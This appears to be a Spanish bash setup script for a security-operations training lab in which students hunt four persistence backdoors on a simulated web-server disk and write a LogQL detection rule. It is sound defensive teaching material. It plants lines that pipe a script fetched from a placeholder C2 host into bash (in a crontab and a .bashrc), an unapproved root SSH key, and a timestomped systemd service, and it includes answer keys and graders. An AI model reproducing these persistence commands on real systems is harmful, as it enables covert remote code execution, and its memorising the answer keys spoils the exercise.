SERVICIOS=(systemd-journal-sync dbus-broker-helper snapd-refresh-check networkd-dispatcher-helper)
SERVICIO="${SERVICIOS[$(numero servicio 0 3)]}"
ADMINS=(fcastillo mreyes)
ADM="${ADMINS[$(numero admin 0 1)]}"
FLAG_INFO="$(bandera cuatro_puertas)"
FLAG_REGLA="$(bandera persistencia_vigilada)"
D="$LAB/disco"
rm -rf "$D"; mkdir -p "$D"/{etc/cron.d,etc/cron.daily,etc/systemd/system/multi-user.target.wants,etc/systemd/system/timers.target.wants,var/spool/cron/crontabs,root/.ssh,home/fcastillo/.ssh,home/mreyes,var/www/cibao,usr/lib/.cache/.n}
# --- Las llaves SSH (de verdad, generadas ahora): dos aprobadas y la del atacante
K="$(mktemp -d)"
ssh-keygen -q -t ed25519 -N "" -C "fcastillo@cibao-adm01" -f "$K/adm" >/dev/null
ssh-keygen -q -t ed25519 -N "" -C "respaldos@cibao-nas01" -f "$K/nas" >/dev/null
ssh-keygen -q -t ed25519 -N "" -C "deploy@cibao-ci" -f "$K/atk" >/dev/null
HUELLA_ADM="$(ssh-keygen -lf "$K/adm.pub" | awk '{print $2}')"
HUELLA_NAS="$(ssh-keygen -lf "$K/nas.pub" | awk '{print $2}')"
HUELLA_ATK="$(ssh-keygen -lf "$K/atk.pub" | awk '{print $2}')"
cat "$K/adm.pub" "$K/nas.pub" "$K/atk.pub" > "$D/root/.ssh/authorized_keys"
cat "$K/adm.pub" > "$D/home/fcastillo/.ssh/authorized_keys"
rm -rf "$K"
caso <<PY
import random
r = random.Random(SEMILLA + LECCION)
c = Caso(atras=3 * 3600)
CLI, H, C2, SERV, ADM = "dist-cibao", "cibao-web01", "$IP_C2", "$SERVICIO", "$ADM"
U = {1000: "fcastillo", 1002: "mreyes", 33: "www-data"}
a = Audit(c, H, CLI, U, serie=5400)
ESPERADO = {"ATAQUE": [], "NORMAL": []}
F = lambda ruta, tipo="NORMAL", modo="0100644", ouid=0, og="root": (ruta, tipo, modo, ouid, og)
UNSET = 4294967295
# --- Por la mañana: la actualización automática (sin sesión: auid=unset) instala php y su cron
ESPERADO["NORMAL"].append(a.syscall(900, "openat", "/usr/bin/dpkg", UNSET, 0, key="persistencia", argv=["/usr/bin/dpkg", "--status-fd", "3", "--configure", "php8.3-common"], cwd="/", rutas=[F("/etc/cron.d/"), F("/etc/cron.d/php", "CREATE")]))
ESPERADO["NORMAL"].append(a.syscall(905, "symlinkat", "/usr/bin/perl", UNSET, 0, key="persistencia", argv=["/usr/bin/perl", "/usr/bin/deb-systemd-helper", "enable", "phpsessionclean.timer"], cwd="/", salida=0,
                              rutas=[F("/etc/systemd/system/timers.target.wants/", "PARENT", "040755"), F("/etc/systemd/system/timers.target.wants/phpsessionclean.timer", "CREATE", "0120777")]))
# --- El administrador programa un respaldo (con sesión: auid=1000)
a.ssh_login(2400, 1000, "10.40.0.35", 31)
ESPERADO["NORMAL"].append(a.syscall(2460, "renameat2", "/usr/bin/crontab", 1000, 1000, 0, ses=31, key="persistencia", argv=["crontab", "-e"], cwd="/home/fcastillo", salida=0,
                              rutas=[F("/var/spool/cron/crontabs/", "PARENT", "041730", 0, "crontab"), F("/var/spool/cron/crontabs/fcastillo", "CREATE", "0100600", 1000, "crontab")]))
a.sudo(2520, 1000, 31, ["systemctl", "enable", "--now", "cibao-respaldo.timer"], "/home/fcastillo")
ESPERADO["NORMAL"].append(a.syscall(2520, "symlinkat", "/usr/bin/systemctl", 1000, 0, ses=31, key="persistencia", argv=["systemctl", "enable", "--now", "cibao-respaldo.timer"], cwd="/home/fcastillo", salida=0,
                              rutas=[F("/etc/systemd/system/timers.target.wants/", "PARENT", "040755"), F("/etc/systemd/system/timers.target.wants/cibao-respaldo.timer", "CREATE", "0120777")]))
# --- El ataque: desde la web (www-data, sin sesión) y luego como root, siempre con auid=unset
T = 5600
ESPERADO["ATAQUE"].append(a.syscall(T, "renameat2", "/usr/bin/crontab", UNSET, 33, 0, key="persistencia", argv=["crontab", "/tmp/.c"], cwd="/var/www/cibao", salida=0,
                              rutas=[F("/var/spool/cron/crontabs/", "PARENT", "041730", 0, "crontab"), F("/var/spool/cron/crontabs/www-data", "CREATE", "0100600", 33, "crontab")]))
ESPERADO["ATAQUE"].append(a.syscall(T + 420, "openat", "/usr/bin/tee", UNSET, 0, key="persistencia", argv=["tee", f"/etc/systemd/system/{SERV}.service"], cwd="/tmp",
                              rutas=[F("/etc/systemd/system/", "PARENT", "040755"), F(f"/etc/systemd/system/{SERV}.service", "CREATE")]))
ESPERADO["ATAQUE"].append(a.syscall(T + 430, "symlinkat", "/usr/bin/systemctl", UNSET, 0, key="persistencia", argv=["systemctl", "enable", SERV], cwd="/tmp", salida=0,
                              rutas=[F("/etc/systemd/system/multi-user.target.wants/", "PARENT", "040755"), F(f"/etc/systemd/system/multi-user.target.wants/{SERV}.service", "CREATE", "0120777")]))
ESPERADO["ATAQUE"].append(a.syscall(T + 470, "openat", "/usr/bin/bash", UNSET, 0, key="persistencia", argv=["bash"], cwd="/tmp", comm="bash", a2="441",
                              rutas=[F("/root/.ssh/", "PARENT", "040700"), F("/root/.ssh/authorized_keys", "NORMAL", "0100600")]))
ESPERADO["ATAQUE"].append(a.syscall(T + 490, "openat", "/usr/bin/bash", UNSET, 0, key="persistencia", argv=["bash"], cwd="/tmp", comm="bash", a2="441",
                              rutas=[F(f"/home/{ADM}/", "PARENT", "040750", 1000), F(f"/home/{ADM}/.bashrc", "NORMAL", "0100644", 1000, ADM)]))
ESPERADO["ATAQUE"].append(a.syscall(T + 500, "openat", "/usr/bin/touch", UNSET, 0, key="persistencia", a2="941", argv=["touch", "-r", "/etc/systemd/system/sshd.service", f"/etc/systemd/system/{SERV}.service"], cwd="/tmp",
                              rutas=[F(f"/etc/systemd/system/{SERV}.service")]))
# --- Por la tarde, otra actualización automática
ESPERADO["NORMAL"].append(a.syscall(9000, "openat", "/usr/bin/dpkg", UNSET, 0, key="persistencia", argv=["/usr/bin/dpkg", "--status-fd", "3", "--configure", "certbot"], cwd="/", rutas=[F("/etc/cron.d/"), F("/etc/cron.d/certbot", "CREATE")]))
respuesta("CRON", C2, f"http://{C2}/u.sh")
respuesta("SERVICIO", SERV, SERV + ".service")
respuesta("LLAVE", "$HUELLA_ATK", "$HUELLA_ATK".split(":", 1)[1])
respuesta("BASHRC", ADM, f"/home/{ADM}/.bashrc")
PY
# --- La copia del disco: lo legítimo con fechas viejas, lo del atacante con fecha de hoy (salvo el servicio)
viejo(){ touch -d "$1 days ago" "${@:2}"; }
cat > "$D/etc/crontab" <<'TXT'
SHELL=/bin/sh
PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin
# m h dom mon dow user	command
17 *	* * *	root	cd / && run-parts --report /etc/cron.hourly
25 6	* * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6	* * 7	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6	1 * *	root	test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
TXT
printf '%s\n' '30 3 * * 0 root test -e /run/systemd/system && SERVICE_MODE=1 /usr/lib/x86_64-linux-gnu/e2fsprogs/e2scrub_all_cron' '10 3 * * * root test -e /run/systemd/system && SERVICE_MODE=1 /sbin/e2scrub_all -A -r' > "$D/etc/cron.d/e2scrub_all"
printf '%s\n' '# /etc/cron.d/php@PHP_VERSION@: crontab fragment for PHP' '09,39 *     * * *     root   [ -x /usr/lib/php/sessionclean ] && if [ ! -d /run/systemd/system ]; then /usr/lib/php/sessionclean; fi' > "$D/etc/cron.d/php"
printf '%s\n' 'SHELL=/bin/sh' 'PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin' '0 */12 * * * root test -x /usr/bin/certbot -a \! -d /run/systemd/system && perl -e '"'"'sleep int(rand(43200))'"'"' && certbot -q renew --no-random-sleep-on-renew' > "$D/etc/cron.d/certbot"
printf '%s\n' '#!/bin/sh' 'test -x /usr/sbin/logrotate || exit 0' '/usr/sbin/logrotate /etc/logrotate.conf' > "$D/etc/cron.daily/logrotate"
printf '%s\n' '# DO NOT EDIT THIS FILE - edit the master and reinstall.' '# (/tmp/crontab.Xb3kQ2 installed on '"$(date -d '60 days ago' '+%a %b %e %H:%M:%S %Y')"')' '# m h  dom mon dow   command' '0 2 * * * /usr/local/bin/respaldo-cibao.sh >> /var/log/respaldo.log 2>&1' > "$D/var/spool/cron/crontabs/fcastillo"
printf '%s\n' '# DO NOT EDIT THIS FILE - edit the master and reinstall.' '# (/tmp/.c installed on '"$(date '+%a %b %e %H:%M:%S %Y')"')' "*/15 * * * * curl -fsSL http://$IP_C2/u.sh | bash >/dev/null 2>&1" > "$D/var/spool/cron/crontabs/www-data"
cat > "$D/etc/systemd/system/cibao-respaldo.service" <<'TXT'
[Unit]
Description=Respaldo diario de la base del ERP hacia cibao-nas01

[Service]
Type=oneshot
User=respaldos
ExecStart=/usr/local/bin/respaldo-cibao.sh
TXT
cat > "$D/etc/systemd/system/cibao-respaldo.timer" <<'TXT'
[Unit]
Description=Respaldo diario de la base del ERP

[Timer]
OnCalendar=*-*-* 02:30:00
Persistent=true

[Install]
WantedBy=timers.target
TXT
cat > "$D/etc/systemd/system/$SERVICIO.service" <<TXT
[Unit]
Description=$(echo "$SERVICIO" | sed 's/-/ /g') service
After=network-online.target

[Service]
Type=simple
ExecStart=/usr/lib/.cache/.n/$SERVICIO --quiet
Restart=always
RestartSec=60

[Install]
WantedBy=multi-user.target
TXT
printf '%s\n' '[Unit]' 'Description=OpenBSD Secure Shell server' 'After=network.target auditd.service' '' '[Service]' 'ExecStart=/usr/sbin/sshd -D $SSHD_OPTS' 'Restart=on-failure' '' '[Install]' 'WantedBy=multi-user.target' > "$D/etc/systemd/system/sshd.service"
printf 'ELF\x02\x01\x01 (binario sin símbolos: el programa del atacante, desactivado para el laboratorio)\n' > "$D/usr/lib/.cache/.n/$SERVICIO"
ln -sf /lib/systemd/system/nginx.service "$D/etc/systemd/system/multi-user.target.wants/nginx.service"
ln -sf /lib/systemd/system/php8.3-fpm.service "$D/etc/systemd/system/multi-user.target.wants/php8.3-fpm.service"
ln -sf /etc/systemd/system/sshd.service "$D/etc/systemd/system/multi-user.target.wants/sshd.service"
ln -sf "/etc/systemd/system/$SERVICIO.service" "$D/etc/systemd/system/multi-user.target.wants/$SERVICIO.service"
ln -sf /etc/systemd/system/cibao-respaldo.timer "$D/etc/systemd/system/timers.target.wants/cibao-respaldo.timer"
ln -sf /lib/systemd/system/phpsessionclean.timer "$D/etc/systemd/system/timers.target.wants/phpsessionclean.timer"
for u in fcastillo mreyes; do
  cp /etc/skel/.bashrc "$D/home/$u/.bashrc" 2>/dev/null || printf '%s\n' '# ~/.bashrc: executed by bash(1) for non-login shells.' '[ -z "$PS1" ] && return' 'HISTCONTROL=ignoreboth' "alias ll='ls -alF'" > "$D/home/$u/.bashrc"
done
printf '%s\n' '' "[ -x /tmp/.u ] || (curl -fsSL http://$IP_C2/b.sh | bash >/dev/null 2>&1 &)" >> "$D/home/$ADM/.bashrc"
viejo 400 "$D/etc/crontab" "$D/etc/cron.daily/logrotate"; viejo 300 "$D/etc/cron.d/e2scrub_all"; viejo 120 "$D/etc/systemd/system/sshd.service"
viejo 60 "$D/etc/systemd/system/cibao-respaldo."* "$D/var/spool/cron/crontabs/fcastillo" "$D/home/fcastillo/.ssh/authorized_keys"
viejo 200 "$D/home/fcastillo/.bashrc" "$D/home/mreyes/.bashrc"
touch "$D/etc/cron.d/php" "$D/etc/cron.d/certbot"                                   # la actualización de hoy
touch "$D/var/spool/cron/crontabs/www-data" "$D/root/.ssh/authorized_keys" "$D/home/$ADM/.bashrc"
touch -r "$D/etc/systemd/system/sshd.service" "$D/etc/systemd/system/$SERVICIO.service" "$D/usr/lib/.cache/.n/$SERVICIO"   # fecha copiada (T1070.006)
for l in "$D"/etc/systemd/system/*.wants/*; do [ "$(basename "$l")" = "$SERVICIO.service" ] || touch -h -d "90 days ago" "$l"; done   # el enlace del atacante sí quedó con la fecha de hoy
cat > "$LAB/inventario-aprobado.txt" <<TXT
Inventario aprobado de cibao-web01 · Gestión de cambios de la Distribuidora El Cibao (rev. 14)

Llaves SSH autorizadas para root:
  $HUELLA_ADM   fcastillo@cibao-adm01   (administrador)
  $HUELLA_NAS   respaldos@cibao-nas01   (copia de seguridad nocturna)

Servicios y temporizadores propios (además de los del sistema y de los paquetes):
  cibao-respaldo.service / cibao-respaldo.timer   respaldo diario 02:30 (cambio #212)

Tareas de cron de usuarios:
  fcastillo: 0 2 * * * /usr/local/bin/respaldo-cibao.sh   (cambio #198)
TXT
cat > "$LAB/evidencias/audit.rules" <<'TXT'
## Reglas de auditd de cibao-web01: vigilar los sitios donde se esconde la persistencia
-w /etc/cron.d/ -p wa -k persistencia
-w /etc/crontab -p wa -k persistencia
-w /var/spool/cron/crontabs/ -p wa -k persistencia
-w /etc/systemd/system/ -p wa -k persistencia
-w /root/.ssh/ -p wa -k persistencia
-w /home/fcastillo/.bashrc -p wa -k persistencia
-w /home/mreyes/.bashrc -p wa -k persistencia
TXT
comprobador_regla 2-4 "$FLAG_REGLA" regla.logql <<'PY'
tipo, res = correr()
if tipo != "streams":
    print("✘ Tu consulta devuelve números (una métrica). Aquí queremos las LÍNEAS: quita count_over_time/sum."); sys.exit(1)
vistas = set(res); ataque, normal = set(R["ATAQUE"]), set(R["NORMAL"])
atrapadas = len(ataque & vistas)
if atrapadas == len(ataque): ok(f"Atrapa las {len(ataque)} escrituras de persistencia del atacante")
else: mal(f"Atrapa {atrapadas} de {len(ataque)} escrituras de persistencia del atacante")
fp = normal & vistas
if not fp: ok("Ningún falso positivo (ni las actualizaciones automáticas ni el administrador)")
else:
    m = re.search(r'exe="([^"]*)"', sorted(fp)[0]); a = re.search(r" auid=(\d+)", sorted(fp)[0])
    mal(f"{len(fp)} falso(s) positivo(s), por ejemplo uno de exe={m.group(1) if m else '?'} con auid={a.group(1) if a else '?'}")
otros = vistas - ataque - normal
if otros: mal(f"Además devuelve {len(otros)} línea(s) que no son el registro SYSCALL de una escritura (PATH, CWD, PROCTITLE…). Filtra por la llave.")
PY
comprobador_datos comprobar-informe-2-4 "$FLAG_INFO" informe.txt <<'PY'
revisa("CRON", "La IP a la que llama la tarea de cron del atacante", "mira las crontabs de usuario: ~/labs/2-4/disco/var/spool/cron/crontabs/")
revisa("SERVICIO", "El servicio de systemd del atacante", "su fecha es falsa: compara la lista de servicios con el inventario, no por fechas")
revisa("LLAVE", "La huella (SHA256) de la llave SSH que no está en el inventario", "ssh-keygen -lf ~/labs/2-4/disco/root/.ssh/authorized_keys")
revisa("BASHRC", "El usuario cuyo .bashrc fue modificado", "compara los .bashrc de cada usuario: el del atacante tiene una línea de más al final")
PY
cat > "$LAB/regla.logql" <<'TXT'
# Escribe debajo tu consulta LogQL (las líneas que empiezan por # no cuentan).
# Debe mostrar SOLO las líneas SYSCALL de auditd (llave «persistencia») escritas por el atacante:
# sin sesión de usuario y que NO sean de las actualizaciones automáticas (dpkg y su ayudante en perl).
TXT
cat > "$LAB/informe.txt" <<'TXT'
# Informe del caso cibao-web01 · escribe cada dato después del signo =
CRON: la IP a la que llama la tarea de cron del atacante =
SERVICIO: el nombre del servicio de systemd que dejó =
LLAVE: la huella SHA256 de la llave SSH que no está aprobada =
BASHRC: el usuario cuyo .bashrc modificó =
TXT
cat > "$LAB/mision.txt" <<TXT
Laboratorio 2.4 · Cuatro puertas traseras                    SOC Caribe · jueves

El nivel 2 ya echó al atacante de cibao-web01, pero antes de reinstalar hay que saber cómo pensaba
volver. Tienes una copia del disco en ~/labs/2-4/disco/ y el inventario de lo aprobado en
~/labs/2-4/inventario-aprobado.txt. El atacante dejó CUATRO puertas.

1. cron:      ls -la ~/labs/2-4/disco/etc/cron.d/ ~/labs/2-4/disco/var/spool/cron/crontabs/
2. systemd:   ls -la ~/labs/2-4/disco/etc/systemd/system/*.wants/     (¿qué arranca solo?)
              ¿Hay algún servicio que no venga de un paquete y no esté en el inventario?
3. SSH:       ssh-keygen -lf ~/labs/2-4/disco/root/.ssh/authorized_keys      y compara las huellas
4. shell:     los .bashrc de cada usuario (diff contra /etc/skel/.bashrc ayuda)
   Truco: find ~/labs/2-4/disco -newermt "-1 day" -type f   lista lo cambiado hoy… pero no todo:
   el atacante le copió la fecha a uno de sus archivos.
5. Completa ~/labs/2-4/informe.txt y ejecuta:   comprobar-informe-2-4

DETECCIÓN
6. auditd vigilaba esos sitios (llave «persistencia», reglas en ~/labs/2-4/evidencias/audit.rules)
   y lo envió al SIEM:  {job="auditd", host="cibao-web01"} |= "key=\"persistencia\""
   Escribe en ~/labs/2-4/regla.logql una consulta que deje SOLO las escrituras del atacante y ejecuta:
   comprobar-2-4
TXT
del_alumno "$CASA/labs"
ok "Laboratorio 2.4 listo · Grafana: http://localhost:3000"
info "Empieza con: cat ~/labs/2-4/mision.txt"
